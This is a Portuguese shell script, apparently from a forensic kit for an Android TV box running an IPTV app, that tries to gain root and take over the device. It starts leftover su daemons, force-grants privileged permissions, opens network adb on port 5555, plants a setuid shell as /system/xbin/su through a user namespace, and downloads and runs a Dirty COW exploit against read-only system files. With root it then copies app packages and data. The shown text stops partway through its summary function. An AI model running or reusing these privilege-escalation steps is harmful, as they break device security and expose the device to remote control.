#!/bin/sh
# root.sh — tenta virar root na caixa e assumir o controle (idempotente).
#
# O "Coletar e enviar" do app e o `coleta.sh --root` chamam este script quando
# ele existir ao lado do coleta.sh; o app roda `sh root.sh <dir do app>`.
# Saída: stdout + um root.txt no 1º dir gravável ($1, ao lado do script,
# /storage/emulated/0, /sdcard, $TMPDIR, .) — o app lê do dir dele:
#
#   sh root.sh              # sonda e grava root.txt onde der
#   sh root.sh > root.txt   # o stdout também vira o relatório
#   sh root.sh /caminho     # root.txt também em /caminho
#
# Sondagens (na ordem; cada uma grava `ok:`/`falta:` e a saída capturada):
#   0 inventário: /proc/version, props de su/root/adb, su/daemonsu/busybox,
#     mounts, max_user_namespaces, /proc/mounts, recovery, boot reason
#   1 su parado: daemonsu --daemon/--daemon-detach em /system/bin e /system/xbin,
#     setsu, setprop ctl.start/restart daemonsu e setsu, su -v, su -c id,
#     su 0 id, su id, magisk -v/--daemon — qualquer uid=0 é ROOT
#   2 permissões do próprio app: pm grant DUMP/WRITE_SECURE_SETTINGS/
#     SET_ACTIVITY_WATCHER/PACKAGE_USAGE_STATS; dumpsys; adb_enabled
#   3 adb de rede: adb_enabled 1, ctl.start adbd, service.adb.tcp.port,
#     5555 escutando (netstat / /proc/net/tcp), "da LAN: adb connect IP:5555"
#   4 user namespace: unshare -Ur id; unshare -U -m (remount /system, su em
#     /system/xbin com 4755); toybox unshare
#   5 dirty cow (CVE-2016-5195): root/dirtyc0w-aarch64 (estático, zig)
#     gravando /data/local/tmp/dc-test e, se /system for ro, /system/xbin/su
#   6 Termux: pm path, am start; "pkg install openssh → sshd :8022; tsu"
#   7 recuperação/flash: init.rc com su, ro.bootmode, /recovery, reboot recovery
#   9 evidência do app instalado (só com root): pm path → apks/installed-<pkg>.apk
#     (base + splits), /data/dalvik-cache filtrado (teto 200 MB), ls /data/data,
#     .properties, dumpsys package — tudo no dir do $1 (o mesmo da coleta)
#   8 resumo: ROOT=1|0, qual sonda funcionou e o próximo passo
#
# Nada aqui aborta: comando que falta vira linha `falta:`. Saída sempre 0 —
# o root.txt é o relatório, não o erro.

PKG_KIT=com.figueiroa.caixapreta
PKG_APP=com.interactive.brasiliptv
PKG_TERMUX=com.termux
REPO=cfigueiroa/caixa-preta

# ---------- estado ----------
SELF=$(CDPATH= cd -- "$(dirname -- "$0")" 2>/dev/null && pwd) || SELF=$(dirname -- "$0")
TMPD=${TMPDIR:-/tmp}
ROOT=0            # 1 se alguma sonda deu uid=0 / takeover
ROOTWHY=""        # qual sonda deu root
WON=""            # todas as sondas que funcionaram
NOK=0; NFA=0      # contagem ok:/falta: deste arquivo
CAP=""; RC=0      # saída/código da última cap()
DS_RUNNING=0      # init.svc.daemonsu running?
ADBD_OK=0; IP3=""; PORT3=""
NS_OK=0; NS_SU=0
DC_OK=0; DC_SU=0
TERMUX_OK=0
EV_OK=0           # sonda 9: evidência do app instalado gravada?
EV=""             # dir das evidências (mesmo do root.txt)

# root.txt em arquivo além do stdout: o app passa o dir dele em $1; sem $1, o
# 1º dir gravável (ao lado do script, /storage/emulated/0, /sdcard, $TMPDIR, .)
OUTDIR=$1
[ -n "$OUTDIR" ] && mkdir -p "$OUTDIR" 2>/dev/null
ROOTF=""
for d in "$OUTDIR" "$SELF" /storage/emulated/0 /sdcard "$TMPD" .; do
  [ -n "$d" ] && [ -d "$d" ] || continue
  touch "$d/.rootsh-f" 2>/dev/null && { rm -f "$d/.rootsh-f"; ROOTF=$d/root.txt; break; }
done
[ -n "$ROOTF" ] && : > "$ROOTF" 2>/dev/null

# ---------- ajuda ----------
have(){ command -v "$1" >/dev/null 2>&1 || [ -x "/system/bin/$1" ] || [ -x "/system/xbin/$1" ]; }
# emit <formato> [args...]: imprime no stdout e grava no root.txt (se houver)
emit(){
  f=$1; shift
  printf "$f" "$@"
  if [ -n "$ROOTF" ]; then printf "$f" "$@" >> "$ROOTF"; fi
}
head2(){ emit '\n== %s ==\n' "$1"; }
# show <texto>: imprime no stdout e grava no root.txt (se houver)
show(){
  [ -n "$1" ] || return 0
  printf '%s\n' "$1"
  [ -n "$ROOTF" ] && printf '%s\n' "$1" >> "$ROOTF"
  return 0
}
ok(){ NOK=$((NOK + 1)); emit 'ok: %s\n' "$1"; }
falta(){ NFA=$((NFA + 1)); emit 'falta: %s\n' "$1"; }
win(){ WON="${WON:+$WON; }$1"; }
setwhy(){ [ -n "$ROOTWHY" ] || ROOTWHY="$1"; }
# cap <cmd...>: roda e guarda a saída em $CAP e o código em $RC
cap(){ CAP=$(sh -c "$*" 2>&1); RC=$?; }
# cap2 <cmd...>: como cap, mas imprime a saída capturada (para obter valores)
cap2(){ cap "$@"; printf '%s\n' "$CAP"; }
# out: imprime $CAP com recuo de 4
out(){ [ -n "$CAP" ] || return 0; show "$(printf '%s\n' "$CAP" | sed 's/^/    /')"; return 0; }
# runto <segundos> <cmd...>: roda com teto (timeout se houver; senão sleep+kill)
runto(){
  s=$1; shift
  f=$TMPD/.rootsh.$$
  if command -v timeout >/dev/null 2>&1; then
    timeout "$s" sh -c "$*" 2>&1
  else
    sh -c "$*" > "$f" 2>&1 &
    p=$!
    sleep "$s"
    kill "$p" 2>/dev/null
    wait "$p" 2>/dev/null
    cat "$f" 2>/dev/null
  fi
  rm -f "$f"
}
# tryroot <cmd...>: roda com teto de 5 s e marca ROOT se a saída tiver uid=0
tryroot(){
  emit '    $ %s\n' "$*"
  O=$(runto 5 "$*" 2>&1)
  [ -n "$O" ] && show "$(printf '%s\n' "$O" | sed 's/^/    /')"
  case "$O" in *uid=0*) ROOT=1; return 0 ;; esac
  return 1
}
# toolpath <cmd>: caminho da ferramenta (PATH, /system/bin, /system/xbin) ou -
toolpath(){
  P=$(command -v "$1" 2>/dev/null) || true
  [ -n "$P" ] && { printf '%s\n' "$P"; return 0; }
  [ -x "/system/bin/$1" ] && { printf '/system/bin/%s\n' "$1"; return 0; }
  [ -x "/system/xbin/$1" ] && { printf '/system/xbin/%s\n' "$1"; return 0; }
  printf -- '-\n'
}

# ---------- 0. inventário ----------
p0(){
  head2 "0. inventário"
  emit '    data: %s\n' "$(date 2>/dev/null)"
  emit '    uid: %s\n' "$(id 2>/dev/null)"
  emit '    model: %s\n' "$(getprop ro.product.model 2>/dev/null)"
  emit '    android: %s (sdk %s)\n' \
    "$(getprop ro.build.version.release 2>/dev/null)" \
    "$(getprop ro.build.version.sdk 2>/dev/null)"
  cap cat /proc/version; out
  if [ "$RC" = 0 ]; then ok "inventario: /proc/version"; else falta "inventario: /proc/version"; fi
  if have getprop; then
    cap "getprop | grep -iE 'su|magisk|kingroot|root|adb|debuggable|secure'"; out
    if [ "$RC" = 0 ]; then ok "inventario: props su/root/adb"; else falta "inventario: props su/root/adb (grep vazio)"; fi
    for p in ro.build.tags ro.debuggable ro.secure sys.boot.reason last_reboot_reason ro.bootmode; do
      cap "getprop $p"
      emit '    %s=%s\n' "$p" "$CAP"
    done
    ok "inventario: build/boot props"
  else
    falta "inventario: getprop ausente (não é Android?)"
  fi
  cap "ls -l /system/xbin/su /system/bin/su /system/xbin/daemonsu /system/bin/daemonsu /system/bin/setsu /system/xbin/busybox /system/bin/toybox /system/xbin/ 2>&1"; out
  if [ "$RC" = 0 ]; then ok "inventario: su/daemonsu/busybox/toybox em /system"; else falta "inventario: ls de su/daemonsu/busybox (RC $RC)"; fi
  T=""
  for c in busybox toybox unshare nsenter setprop getprop svc pm cmd am monkey su magisk daemonsu setsu timeout curl; do
    P=$(toolpath "$c")
    emit '    %-10s %s\n' "$c" "$P"
    T="$T $c"
  done
  ok "inventario: ferramentas ($T)"
  cap "mount | grep -E ' /system | /data | /cache '"; out
  if [ "$RC" = 0 ]; then ok "inventario: mounts de /system /data /cache"; else falta "inventario: mount grep vazio (RC $RC)"; fi
  cap cat /proc/sys/user/max_user_namespaces; out
  if [ "$RC" = 0 ] && [ -n "$CAP" ] && [ "$CAP" != 0 ]; then
    ok "inventario: max_user_namespaces=$CAP"
  else
    falta "inventario: max_user_namespaces (${CAP:-vazio} — user namespaces desligados?)"
  fi
  cap "cat /proc/mounts | head -20"; out
  if [ "$RC" = 0 ]; then ok "inventario: /proc/mounts (20 primeiras linhas)"; else falta "inventario: /proc/mounts"; fi
  cap "ls /cache/recovery /sdcard/aml* /flash 2>/dev/null"; out
  if [ -n "$CAP" ]; then ok "inventario: /cache/recovery /sdcard/aml* /flash"; else falta "inventario: /cache/recovery /sdcard/aml* /flash vazios"; fi
}

# ---------- 1. su parado (daemonsu/KingRoot/Magisk) ----------
p1(){
  head2 "1. su parado (daemonsu/KingRoot/Magisk)"
  if [ "$(id -u 2>/dev/null)" = 0 ]; then
    ROOT=1; setwhy "já é uid=0 (adb root?)"
    ok "sonda 1: o processo já é uid=0 — as sondas seguem para registro"
  fi
  for v in "su -v" "su --version"; do
    emit '    $ %s\n' "$v"
    show "$(runto 3 "$v" 2>&1 | sed 's/^/    /')"
  done
  for d in /system/xbin/daemonsu /system/bin/daemonsu; do
    [ -x "$d" ] || continue
    emit '    $ %s --daemon\n' "$d"
    show "$(runto 5 "$d --daemon" 2>&1 | sed 's/^/    /')"
    emit '    $ %s --daemon-detach\n' "$d"
    show "$(runto 5 "$d --daemon-detach" 2>&1 | sed 's/^/    /')"
  done
  if have daemonsu && [ ! -x /system/xbin/daemonsu ] && [ ! -x /system/bin/daemonsu ]; then
    emit '    $ daemonsu --daemon\n'
    show "$(runto 5 "daemonsu --daemon" 2>&1 | sed 's/^/    /')"
  fi
  for d in /system/bin/setsu /system/xbin/setsu; do
    [ -x "$d" ] || continue
    emit '    $ %s\n' "$d"
    show "$(runto 5 "$d </dev/null" 2>&1 | sed 's/^/    /')"
  done
  if have setprop; then
    cap "setprop ctl.start daemonsu 2>&1"; out
    cap "setprop ctl.start setsu 2>&1"; out
    cap "setprop ctl.restart daemonsu 2>&1"; out
    sleep 2
    cap getprop init.svc.daemonsu
    emit '    init.svc.daemonsu apos ctl.start/restart: %s\n' "${CAP:-vazio}"
    if [ "$CAP" = running ]; then
      DS_RUNNING=1
      ok "sonda 1: daemonsu de pé após setprop ctl.start"
      win "sonda 1 (ctl.start daemonsu)"
    fi
  fi
  sleep 2
  if have getprop; then
    cap getprop init.svc.daemonsu; out
    emit '    init.svc.daemonsu=%s\n' "${CAP:-vazio}"
    if [ "$CAP" = running ]; then
      DS_RUNNING=1
      ok "sonda 1: init.svc.daemonsu=running"
      win "sonda 1 (daemonsu running)"
    else
      falta "sonda 1: init.svc.daemonsu=${CAP:-vazio} (daemonsu não subiu)"
    fi
  fi
  for c in "su -c id" "su 0 id" "su id" "setsu </dev/null" "magisk -v" "magisk --version" "magisk --daemon"; do
    if tryroot "$c"; then
      ok "sonda 1: ROOT via [$c]"
      setwhy "sonda 1 ($c)"
      win "sonda 1 ($c)"
    fi
  done
  cap "su -c id 2>&1"; out
  case "$CAP" in
    *uid=0*)
      ROOT=1; setwhy "sonda 1 (su -c id, após daemonsu)"
      ok "sonda 1: su -c id deu uid=0 no fim"
      ;;
  esac
  if [ "$ROOT" = 0 ]; then
    falta "sonda 1: nenhum su/daemonsu/magisk deu uid=0 (daemonsu parado; KingRoot sem app?"
  fi
}

# ---------- 2. permissões do próprio app ----------
p2(){
  head2 "2. permissões do próprio app"
  have pm || { falta "sonda 2: pm ausente"; return 0; }
  MY=$PKG_KIT
  cap "pm list packages 2>/dev/null | sed 's/^package://' | grep -x $MY"
  if [ "$RC" != 0 ] || [ -z "$CAP" ]; then
    cap "pm list packages 2>/dev/null | sed 's/^package://' | grep -i caixa | head -1"
    [ -n "$CAP" ] && MY=$CAP
  fi
  emit '    pacote: %s\n' "$MY"
  G=0
  for p in DUMP WRITE_SECURE_SETTINGS SET_ACTIVITY_WATCHER PACKAGE_USAGE_STATS READ_EXTERNAL_STORAGE WRITE_EXTERNAL_STORAGE; do
    cap "pm grant $MY android.permission.$p 2>&1"; out
    if [ "$RC" = 0 ]; then
      ok "sonda 2: grant android.permission.$p"
      G=$((G + 1))
    else
      falta "sonda 2: grant android.permission.$p (RC $RC)"
    fi
  done
  cap "dumpsys package $MY 2>&1 | head -5"; out
  if [ "$RC" = 0 ]; then ok "sonda 2: dumpsys package $MY (5 linhas)"; else falta "sonda 2: dumpsys package $MY (RC $RC)"; fi
  cap "dumpsys package $PKG_APP 2>&1 | head -5"; out
  if [ "$RC" = 0 ]; then ok "sonda 2: dumpsys package $PKG_APP (5 linhas)"; else falta "sonda 2: dumpsys package $PKG_APP (RC $RC)"; fi
  cap "settings get global adb_enabled"; out
  emit '    adb_enabled=%s\n' "${CAP:-vazio}"
  if [ "$G" -gt 0 ]; then
    win "sonda 2 ($G grants)"
  else
    falta "sonda 2: nenhum pm grant saiu ok (manifesto sem <uses-permission>? RC $RC)"
  fi
}

# ---------- 3. adb de rede ----------
p3(){
  head2 "3. adb de rede (porta 5555)"
  have settings || { falta "sonda 3: settings ausente"; return 0; }
  cap "settings put global adb_enabled 1 2>&1"; out
  if [ "$RC" = 0 ]; then ok "sonda 3: adb_enabled=1"; else falta "sonda 3: settings put adb_enabled (RC $RC)"; fi
  if have setprop; then
    cap "setprop ctl.start adbd 2>&1"; out
    sleep 1
  fi
  AD=""
  if have getprop; then
    cap getprop init.svc.adbd; out
    AD=$CAP
    cap getprop service.adb.tcp.port; out
    PORT3=$CAP
  fi
  cap "netstat -ltn 2>/dev/null | grep 5555"; N1=$CAP; out
  cap "grep -i 15B3 /proc/net/tcp 2>/dev/null"; N2=$CAP; out
  emit '    netstat 5555: %s\n    /proc/net/tcp 15B3: %s\n' "${N1:-vazio}" "${N2:-vazio}"
  if [ -n "$N1" ] || [ -n "$N2" ] || [ "$AD" = running ]; then
    ADBD_OK=1
    ok "sonda 3: adbd de pé (svc=${AD:-?}, porta ${PORT3:-5555})"
    win "sonda 3 (adbd)"
  else
    falta "sonda 3: adbd não subiu (svc=${AD:-?}; ctl.start negado?)"
  fi
  IP3=""
  if have getprop; then
    for i in eth0 wlan0; do
      cap "getprop dhcp.$i.ipaddress"
      if [ -n "$CAP" ]; then IP3=$CAP; break; fi
    done
  fi
  if [ -z "$IP3" ] && have ip; then
    cap "ip -4 addr 2>/dev/null | grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' | grep -v 127.0.0.1 | head -1"
    IP3=$CAP
  fi
  if [ -z "$IP3" ] && have ifconfig; then
    cap "ifconfig -a 2>/dev/null | grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' | grep -v 127.0.0.1 | head -1"
    IP3=$CAP
  fi
  emit '    da LAN: adb connect %s:%s\n' "${IP3:-IP_DA_CAIXA}" "${PORT3:-5555}"
  if [ -n "$IP3" ]; then ok "sonda 3: IP da caixa ${IP3}"; else falta "sonda 3: IP da caixa não encontrado"; fi
}

# ---------- 4. user namespace (root de namespace) ----------
p4(){
  head2 "4. user namespace (root de namespace)"
  U=""
  if have unshare; then U=unshare; fi
  if [ -z "$U" ] && have toybox; then
    cap "toybox --list 2>/dev/null | grep -x unshare"
    [ "$RC" = 0 ] && [ -n "$CAP" ] && U="toybox unshare"
  fi
  if [ -z "$U" ]; then
    falta "sonda 4: unshare ausente (nem toybox unshare)"
    return 0
  fi
  emit '    unshare: %s\n' "$U"
  cap "cat /proc/sys/user/max_user_namespaces 2>/dev/null"
  emit '    max_user_namespaces: %s\n' "${CAP:-?}"
  # -r (mapeia root) pode não existir no toybox antigo: tenta as variantes
  NSARG=""
  for a in "-Ur" "-U -r" "--user --map-root-user" "-U"; do
    emit '    $ %s %s sh -c id\n' "$U" "$a"
    cap "$U $a sh -c id 2>&1"; out
    case "$CAP" in
      *uid=0*)
        NS_OK=1; NSARG=$a
        ok "sonda 4: $U $a dá uid=0 (root de namespace)"
        ROOT=1; setwhy "sonda 4 (user namespace)"
        win "sonda 4 ($U $a)"
        break
        ;;
    esac
  done
  [ -n "$NSARG" ] || falta "sonda 4: nenhuma variante de $U -U deu uid=0 (seccomp? CONFIG_USER_NS?)"
  # takeover: namespace de user+mount remonta /system e cria o su com 4755
  cap "ls -l /system/xbin/su 2>&1"; SU_BEFORE=$CAP
  cap "$U -U -m sh -c 'id; mount -o rw,remount /system 2>&1; mkdir -p /system/xbin 2>/dev/null; cp /system/bin/sh /system/xbin/su 2>&1; chmod 4755 /system/xbin/su 2>&1; sync; ls -l /system/xbin/su' 2>&1"; out
  cap "ls -l /system/xbin/su 2>&1"; out
  if [ -u /system/xbin/su ] 2>/dev/null; then
    NS_SU=1
    if [ "$CAP" != "$SU_BEFORE" ]; then
      ok "sonda 4: /system/xbin/su novo com setuid (criado dentro do namespace)"
      ROOT=1; setwhy "sonda 4 (su em /system/xbin via namespace)"
      win "sonda 4 (su 4755)"
    else
      ok "sonda 4: /system/xbin/su já existia com setuid (não criado agora)"
    fi
  else
    falta "sonda 4: /system/xbin/su sem setuid (RC $RC; /system ro?)"
  fi
  cap "/system/xbin/su id 2>&1 || su -c id 2>&1"; out
  case "$CAP" in
    *uid=0*) ok "sonda 4: o su deu uid=0"; ROOT=1; setwhy "sonda 4 (su uid=0)" ;;
    *) emit '    su: %s\n' "$(printf '%s' "$CAP" | head -1)" ;;
  esac
}

# ---------- 5. dirty cow (CVE-2016-5195) ----------
p5(){
  head2 "5. dirty cow (CVE-2016-5195)"
  cap uname -r; out
  emit '    kernel: %s\n' "$CAP"
  ABI=""
  have getprop && { cap getprop ro.product.cpu.abi; ABI=$CAP; }
  [ -z "$ABI" ] && ABI=$(uname -m 2>/dev/null)
  emit '    abi: %s\n' "$ABI"
  case "$ABI" in
    aarch64*|arm64*) DCF=dirtyc0w-aarch64; ALT=dirtyc0w-armeabi-v7a ;;
    arm*) DCF=dirtyc0w-armeabi-v7a; ALT=dirtyc0w-aarch64 ;;
    *) DCF=dirtyc0w-aarch64; ALT=dirtyc0w-armeabi-v7a ;;
  esac
  DCS=""
  for c in "$SELF/dirtyc0w" /data/local/tmp/dirtyc0w "$SELF/$DCF" "$SELF/root/$DCF" /data/local/tmp/$DCF "$SELF/$ALT" "$SELF/root/$ALT"; do
    [ -f "$c" ] && { DCS=$c; break; }
  done
  WD=""
  for d in /data/local/tmp "$SELF" "$SELF/root" "$TMPD" .; do
    [ -d "$d" ] || continue
    touch "$d/.rootsh-w" 2>/dev/null && { rm -f "$d/.rootsh-w"; WD=$d; break; }
  done
  emit '    dir gravável: %s\n' "${WD:-nenhum}"
  if [ -z "$DCS" ] && have curl && [ -n "$WD" ]; then
    emit '    $ curl -fsSL https://raw.githubusercontent.com/%s/main/root/%s -o %s/dirtyc0w\n' "$REPO" "$DCF" "$WD"
    curl -fsSL "https://raw.githubusercontent.com/$REPO/main/root/$DCF" -o "$WD/dirtyc0w" 2>/dev/null && DCS=$WD/dirtyc0w
  fi
  if [ -z "$DCS" ]; then
    falta "sonda 5: $DCF ausente (nem ao lado, nem root/, nem /data/local/tmp, nem download)"
    return 0
  fi
  if [ "$DCS" != "$WD/dirtyc0w" ]; then
    cp "$DCS" "$WD/dirtyc0w" 2>/dev/null || DCS=""
  fi
  if [ -z "$DCS" ]; then
    falta "sonda 5: copiar $DCF para $WD falhou"
    return 0
  fi
  chmod +x "$WD/dirtyc0w" 2>/dev/null
  emit '    binário: %s (de %s)\n' "$WD/dirtyc0w" "$DCS"
  printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA' > "$WD/dc-test" 2>/dev/null
  cap "\"$WD/dirtyc0w\" \"$WD/dc-test\" PWNED 2>&1"; out
  V=$(head -c 5 "$WD/dc-test" 2>/dev/null)
  emit '    dc-test depois: "%s"\n' "$V"
  if [ "$V" = PWNED ]; then
    DC_OK=1
    ok "sonda 5: dirtycow escreveu dc-test (dir gravável: escreve por memcpy mesmo sem o CVE; o veredito é o mount ro abaixo)"
  else
    falta "sonda 5: dc-test ficou \"$V\" (RC $RC)"
  fi
  # veredito prático: gravar um arquivo de mount RO (é o que importa p/ takeover)
  cap "grep -E ' /system | / | /system_ext | /vendor ' /proc/mounts | grep -E ' ro[, ]' | head -1 | awk '{print \$2}'"
  ROMP=$CAP
  emit '    mount ro: %s\n' "${ROMP:-nenhum}"
  ROF=""
  if [ -n "$ROMP" ]; then
    for f in "$ROMP/xbin/su" "$ROMP/bin/sh" "$ROMP/bin/toybox" "$ROMP/init"; do
      [ -e "$f" ] && { ROF=$f; break; }
    done
  fi
  if [ -n "$ROF" ]; then
    cap "\"$WD/dirtyc0w\" \"$ROF\" DIRTYCOW 2>&1"; out
    if [ "$RC" = 0 ]; then
      DC_RO=1
      ok "sonda 5: dirtycow gravou $ROF com o mount ro (kernel $(uname -r); o CVE é <= 4.8 — em kernel novo a escrita via page cache pode passar mesmo assim)"
      ROOT=1; setwhy "sonda 5 (dirty cow em mount ro)"
      win "sonda 5 (dirty cow)"
    else
      falta "sonda 5: dirtycow em $ROF (ro) não escreveu (RC $RC) — kernel >= 4.9 tem o fix do CVE"
    fi
  else
    emit '    nenhum arquivo em mount ro para testar (sem mount ro?)\n'
  fi
  # spec: /system ro + su existir sem setuid → tenta gravar o su (só se existir)
  cap "grep -E ' /system | / | /system_ext | /vendor ' /proc/mounts | grep -cE ' ro([, ]|$)'"
  SYSRO=0
  [ "${CAP:-0}" != 0 ] && SYSRO=1
  emit '    /system (ou /) ro: %s\n' "$SYSRO"
  if [ "$SYSRO" = 1 ] && [ -e /system/xbin/su ] && [ ! -u /system/xbin/su ]; then
    cap "\"$WD/dirtyc0w\" /system/xbin/su DIRTYCOW 2>&1"; out
    cap "ls -l /system/xbin/su 2>&1"; out
    if [ "$RC" = 0 ]; then
      DC_SU=1
      ok "sonda 5: dirtycow tocou /system/xbin/su (ro gravável; falta setuid fora do namespace)"
      win "sonda 5 (su gravado)"
    else
      falta "sonda 5: dirtycow em /system/xbin/su (RC $RC)"
    fi
  else
    emit '    su em /system/xbin: %s (ro=%s, sem setuid=%s)\n' \
      "$([ -e /system/xbin/su ] && echo existe || echo ausente)" "$SYSRO" \
      "$([ -e /system/xbin/su ] && [ ! -u /system/xbin/su ] && echo sim || echo nao)"
  fi
}

# ---------- 6. Termux ----------
p6(){
  head2 "6. Termux"
  have pm || { falta "sonda 6: pm ausente"; return 0; }
  cap "pm path $PKG_TERMUX 2>&1"; out
  if [ -n "$CAP" ]; then
    TERMUX_OK=1
    ok "sonda 6: Termux instalado ($CAP)"
    cap "am start -n com.termux/.HomeActivity 2>&1 || monkey -p com.termux -c android.intent.category.LAUNCHER 1 2>&1"; out
    if [ "$RC" = 0 ]; then
      ok "sonda 6: Termux aberto (am/monkey)"
    else
      falta "sonda 6: am/monkey falhou (RC $RC)"
    fi
    emit '    no Termux: pkg install openssh → sshd :8022; pkg install tsu (su do Termux)\n'
    win "sonda 6 (Termux)"
  else
    falta "sonda 6: com.termux não instalado (pm path vazio)"
  fi
}

# ---------- 7. recuperação/flash ----------
p7(){
  head2 "7. recuperação/flash"
  cap "ls /system/etc/init*.rc 2>/dev/null | xargs grep -l 'daemonsu\|su' 2>/dev/null"; out
  if [ -n "$CAP" ]; then ok "sonda 7: init.rc que citam daemonsu/su"; else falta "sonda 7: nenhum init*.rc cita daemonsu/su"; fi
  if have getprop; then
    cap getprop ro.bootmode; out
    emit '    ro.bootmode=%s\n' "${CAP:-vazio}"
  fi
  cap "ls -ld /recovery /recovery/root /cache/recovery /cache/recovery/command 2>/dev/null"; out
  if [ -n "$CAP" ]; then ok "sonda 7: dirs de recovery"; else falta "sonda 7: /recovery e /cache/recovery ausentes"; fi
  emit '    comando: reboot recovery   # entra no recovery do bootloader (flash/Magisk)\n'
  T=""
  for c in aml_update aml_upgrade aml_upgrade_package update flash_tool; do
    P=$(toolpath "$c")
    emit '    %-18s %s\n' "$c" "$P"
    T="$T $c"
  done
  ok "sonda 7: ferramentas de flash ($T)"
}

# ---------- 9. evidência do app instalado (só com root) ----------
p9(){
  head2 "9. evidência do app instalado (root)"
  if [ "$ROOT" != 1 ]; then
    falta "sonda 9: sem root (sondagens 1-7 não deram uid=0) — pulando evidência"
    return 0
  fi
  # dir das evidências: o mesmo do root.txt ($1 do coleta.sh/app)
  EV="$OUTDIR"
  if [ -z "$EV" ] && [ -n "$ROOTF" ]; then EV=$(dirname -- "$ROOTF"); fi
  [ -n "$EV" ] || EV=/storage/emulated/0
  emit '    dir de evidência: %s\n' "$EV"
  # como rodar como root: já uid=0 roda direto; senão su 0 / su -c / su (stdin)
  SUCMD9=""
  if [ "$(id -u 2>/dev/null)" != 0 ] && have su; then
    for c in "su 0" "su -c" "su"; do
      O=$(runto 5 "$c id" 2>&1)
      case "$O" in *uid=0*) SUCMD9=$c; break ;; esac
    done
    if [ -z "$SUCMD9" ]; then
      falta "sonda 9: ROOT=1 mas nenhum su respondeu id agora — pulando evidência"
      return 0
    fi
  fi
  [ -n "$SUCMD9" ] && emit '    su: %s\n' "$SUCMD9"
  # o script já leva os caminhos gravados: sem aspas aninhadas no su -c
  EVSCR="$TMPD/.rootsh9.$$"
  cat > "$EVSCR" <<EOF
mkdir -p "$EV/apks" "$EV/dalvik-cache"
for p in $PKG_APP $PKG_KIT; do
  pm path "\$p" 2>/dev/null | sed 's/^package://' | tr -d '\r' | while IFS= read -r apk; do
    [ -n "\$apk" ] || continue
    n="$EV/apks/installed-\$p.apk"
    [ -e "\$n" ] && n="$EV/apks/installed-\$p-\$(basename "\$apk")"
    cat "\$apk" > "\$n" 2>/dev/null && echo "copied \$apk -> \$n"
  done
done
for f in /data/dalvik-cache/*brasil* /data/dalvik-cache/*interactive* /data/dalvik-cache/*classichtv* /data/dalvik-cache/*/*brasil* /data/dalvik-cache/*/*interactive* /data/dalvik-cache/*/*classichtv* /data/dalvik-cache/arm*/*brasil* /data/dalvik-cache/arm*/*interactive* /data/dalvik-cache/arm*/*classichtv* /data/dalvik-cache/arm*/*/*brasil* /data/dalvik-cache/arm*/*/*interactive* /data/dalvik-cache/arm*/*/*classichtv*; do
  [ -f "\$f" ] && cp "\$f" "$EV/dalvik-cache/" 2>/dev/null
done
du -sk "$EV/dalvik-cache" 2>/dev/null | awk '{print \$1}' > "$EV/.dckb"
K=\$(cat "$EV/.dckb" 2>/dev/null); K=\${K:-0}
if [ "\$K" -gt 204800 ] 2>/dev/null; then
  find "$EV/dalvik-cache" -type f ! -name '*.dex' ! -name '*.odex' ! -name '*.vdex' -delete 2>/dev/null
  echo "dalvik-cache > 200MB: mantive só .dex/.odex/.vdex"
fi
{ ls -l /data/data/$PKG_APP/ /data/data/$PKG_APP/files/ /data/data/$PKG_APP/files/Documents; } 2>&1 | head -50 > "$EV/data-data-$PKG_APP.txt"
{ ls -l /data/data/$PKG_KIT/ /data/data/$PKG_KIT/files/; } 2>&1 | head -50 > "$EV/data-data-$PKG_KIT.txt"
cat /sdcard/.properties /storage/emulated/0/.properties > "$EV/properties-root.txt" 2>/dev/null
dumpsys package $PKG_APP > "$EV/dumpsys-root-$PKG_APP.txt" 2>&1
dumpsys package $PKG_KIT >> "$EV/dumpsys-root-$PKG_APP.txt" 2>&1
echo EV-DONE
EOF
  if [ "$(id -u 2>/dev/null)" = 0 ]; then
    O=$(sh "$EVSCR" 2>&1)
  else
    case "$SUCMD9" in
      "su 0")  O=$(su 0 sh "$EVSCR" 2>&1) ;;
      "su -c") O=$(su -c "sh $EVSCR" 2>&1) ;;
      "su")    O=$(su < "$EVSCR" 2>&1) ;;
    esac
  fi
  rm -f "$EVSCR"
  [ -n "$O" ] && show "$(printf '%s\n' "$O" | sed 's/^/    /')"
  # relatório de cada peça (ok:/falta:, capturado no root.txt)
  cap "ls -l '$EV'/apks/installed-*.apk 2>&1"; out
  if [ -n "$(ls "$EV"/apks/installed-*.apk 2>/dev/null)" ]; then
    ok "sonda 9: base.apk (+splits) instalados em apks/installed-*.apk"
  else
    falta "sonda 9: .apk instalados (pm path vazio?)"
  fi
  cap "ls '$EV/dalvik-cache' 2>/dev/null | head -20"; out
  NDC=$(cap2 "ls '$EV/dalvik-cache' 2>/dev/null | wc -l")
  DCKB=$(cap2 "du -sk '$EV/dalvik-cache' 2>/dev/null | awk '{print \$1}'")
  if [ -n "$NDC" ] && [ "$NDC" != 0 ]; then
    ok "sonda 9: dalvik-cache ($NDC arquivos, ${DCKB:-?} KB) — entra no tar da coleta"
  else
    falta "sonda 9: dalvik-cache vazio (nenhum *brasil*/*interactive*/*classichtv?)"
  fi
  for f in "$EV/data-data-$PKG_APP.txt" "$EV/data-data-$PKG_KIT.txt" "$EV/properties-root.txt" "$EV/dumpsys-root-$PKG_APP.txt"; do
    cap "head -5 '$f' 2>&1"; out
    if [ -s "$f" ]; then ok "sonda 9: $(basename "$f")"; else falta "sonda 9: $(basename "$f") vazio/ausente"; fi
  done
  EV_OK=1
  win "sonda 9 (evidência do app instalado)"
}

# ---------- 8. resumo ----------
p8(){
  head2 "8. resumo"
  emit 'ROOT=%s\n' "$ROOT"
  emit 'sonda-root: %s\n' "${ROOTWHY:-nenhuma}"
  emit 'sondas-ok:%s\n' "${WON:+ $WON}"
  emit 'contagem: ok=%s falta=%s (este arquivo é o root.txt)\n' "$NOK" "$NFA"
  emit '\n    próximo passo:\n'
  if [ "$ROOT" = 1 ]; then
    if [ "$EV_OK" = 1 ]; then
      emit '      copiar dalvik-cache + base.apk instalado e mandar pro perito: %s\n' "$EV"
    fi
    case "$ROOTWHY" in
      *"daemonsu"*)
        emit '      su -c "<comando>" (daemonsu vivo); se adbd subiu: adb connect %s:5555\n' "${IP3:-IP_DA_CAIXA}" ;;
      *"uid=0"*)
        emit '      já é root: sh -c "<comando>" direto; gravar o kit em /system se quiser\n' ;;
      *"su -c id"*|*"su 0 id"*|*"su id"*)
